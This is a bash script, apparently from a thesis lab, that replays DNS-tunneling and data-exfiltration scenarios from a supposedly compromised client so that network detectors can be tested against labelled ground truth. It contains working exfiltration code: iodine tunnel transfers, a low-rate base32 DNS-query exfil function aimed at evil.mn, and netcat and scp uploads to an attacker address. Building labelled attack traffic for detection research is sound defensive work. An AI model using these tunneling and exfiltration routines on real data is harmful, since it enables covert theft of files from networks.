#!/usr/bin/env bash
# scenarios_client.sh — scenarios that start on the CLIENT (= a compromised
# internal host): DNS tunneling and data exfiltration.
#
#   REPS=5 ./scenarios_client.sh
#   REPS=1 ONLY="DT01 EX01" ./scenarios_client.sh
#
# Preparation on KALI (the attacker's "internet" server), see the guide:
#   * extra address:  ip addr add 198.51.100.66/24 dev eth0
#   * iodine server:  iodined -f -c -P "$TUN_PASS" 10.53.0.1 t.evil.mn
#   * DNS sink for the custom low-rate exfil: the lab resolver forwards
#     *.x.evil.mn to Kali (any answer, even NXDOMAIN, is fine)
#   * TCP sinks:       while true; do nc -l -p 8443 > /dev/null; done
#                      while true; do nc -l -p 443  > /dev/null; done   (as root)
#                      (on the tunnel)  while true; do nc -l -p 9000 > /dev/null; done
#   * an ssh account for scp:  exfil@198.51.100.66
#
# Needs on the client: iodine, dnsutils (dig), netcat-openbsd, openssh-client, sshpass

set -u
cd "$(dirname "$0")"

# ---------- CHANGE to your lab ----------
CLIENT=192.168.10.10          # this host (the source the detectors must flag)
RESOLVER=192.168.10.53        # the lab DNS resolver the client normally uses
EVIL_DOMAIN=evil.mn           # attacker domain delegated to Kali
TUN_PASS='<LAB_PASSWORD>'
KALI_EXT=198.51.100.66        # Kali's "internet" address
EXFIL_USER=exfil; EXFIL_PASS='<LAB_PASSWORD>'
REPS=${REPS:-5}
GAP_MIN=${GAP_MIN:-300}; GAP_MAX=${GAP_MAX:-600}
ONLY=${ONLY:-}
export GT_FILE=${GT_FILE:-./ground_truth_client.csv}
# ----------------------------------------

mkdir -p data
for s in 1 5 20 30 40 50 100 200; do
  [ -f "data/${s}M.bin" ] || head -c "${s}M" /dev/urandom > "data/${s}M.bin"
done
[ -f data/5K.bin ]  || head -c 5000  /dev/urandom > data/5K.bin
[ -f data/20K.bin ] || head -c 20000 /dev/urandom > data/20K.bin

SCP="sshpass -p $EXFIL_PASS scp -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null"

cat > /tmp/thesis_fn.sh <<EOF
iodine_transfer() {   # \$1 = file, \$2 = extra iodine options (e.g. "-T CNAME")
  sudo iodine -f -P '$TUN_PASS' \$2 $RESOLVER t.$EVIL_DOMAIN > /tmp/iodine.log 2>&1 &
  for i in \$(seq 1 30); do ip addr | grep -q 10.53.0. && break; sleep 1; done
  nc -q 2 10.53.0.1 9000 < "\$1"
  sudo pkill -f "iodine -f"; sleep 2
}
dns_lowrate() {      # \$1 = file, \$2 = seconds between queries
  base32 -w0 < "\$1" | tr -d '=' | tr 'A-Z' 'a-z' | fold -w 50 | nl -nln -w1 -s' ' |
  while read -r i chunk; do
    dig +short +tries=1 +time=1 @$RESOLVER "\$chunk.\$i.x.$EVIL_DOMAIN" A > /dev/null
    sleep "\$2"
  done
}
chunked_upload() {   # \$1 = chunks of 1 MB, \$2 = seconds between chunks, \$3 = port
  for i in \$(seq 1 "\$1"); do nc -q 1 $KALI_EXT "\$3" < data/1M.bin; sleep "\$2"; done
}
EOF

# id | attack_type | src | dst | variant | command
SCENARIOS=$(cat <<EOF
DT01|dns_tunnel|$CLIENT|-|iodine-auto-1MB|iodine_transfer data/1M.bin ""
DT02|dns_tunnel|$CLIENT|-|iodine-CNAME-1MB|iodine_transfer data/1M.bin "-T CNAME"
DT03|dns_tunnel|$CLIENT|-|lowrate-20KB-0.2s|dns_lowrate data/20K.bin 0.2
DT04|dns_tunnel|$CLIENT|-|lowrate-5KB-2s|dns_lowrate data/5K.bin 2
DT05|dns_tunnel|$CLIENT|-|lowrate-5KB-10s|dns_lowrate data/5K.bin 10
EX01|exfil|$CLIENT|$KALI_EXT|scp-50MB-fast|$SCP data/50M.bin $EXFIL_USER@$KALI_EXT:/tmp/
EX02|exfil|$CLIENT|$KALI_EXT|nc-200MB-8443|nc -q 2 $KALI_EXT 8443 < data/200M.bin
EX03|exfil|$CLIENT|$KALI_EXT|scp-20MB-50KBps|$SCP -l 400 data/20M.bin $EXFIL_USER@$KALI_EXT:/tmp/
EX04|exfil|$CLIENT|$KALI_EXT|chunks-60x1MB-10s|chunked_upload 60 10 8443
EX05|exfil|$CLIENT|$KALI_EXT|scp-40MB-20KBps|$SCP -l 160 data/40M.bin $EXFIL_USER@$KALI_EXT:/tmp/
EX06|exfil|$CLIENT|$KALI_EXT|nc-30MB-443|nc -q 2 $KALI_EXT 443 < data/30M.bin
EOF
)

RUNLIST=$(for r in $(seq 1 "$REPS"); do echo "$SCENARIOS"; done | shuf)
total=$(echo "$RUNLIST" | grep -c .)
n=0
while IFS='|' read -r id type src dst variant cmd; do
  [ -z "$id" ] && continue
  if [ -n "$ONLY" ] && [[ " $ONLY " != *" $id "* ]]; then continue; fi
  n=$((n+1))
  echo "=== [$n/$total] $id ($variant) ==="
  ./gt_run.sh "$id" "$type" "$src" "$dst" "$variant" -- \
    bash -c "source /tmp/thesis_fn.sh; $cmd" < /dev/null > "logs_${id}_$n.txt" 2>&1
  gap=$(( GAP_MIN + RANDOM % (GAP_MAX - GAP_MIN + 1) ))
  echo "    done, sleeping ${gap}s"
  sleep "$gap"
done <<< "$RUNLIST"

echo "Finished. Ground truth: $GT_FILE"
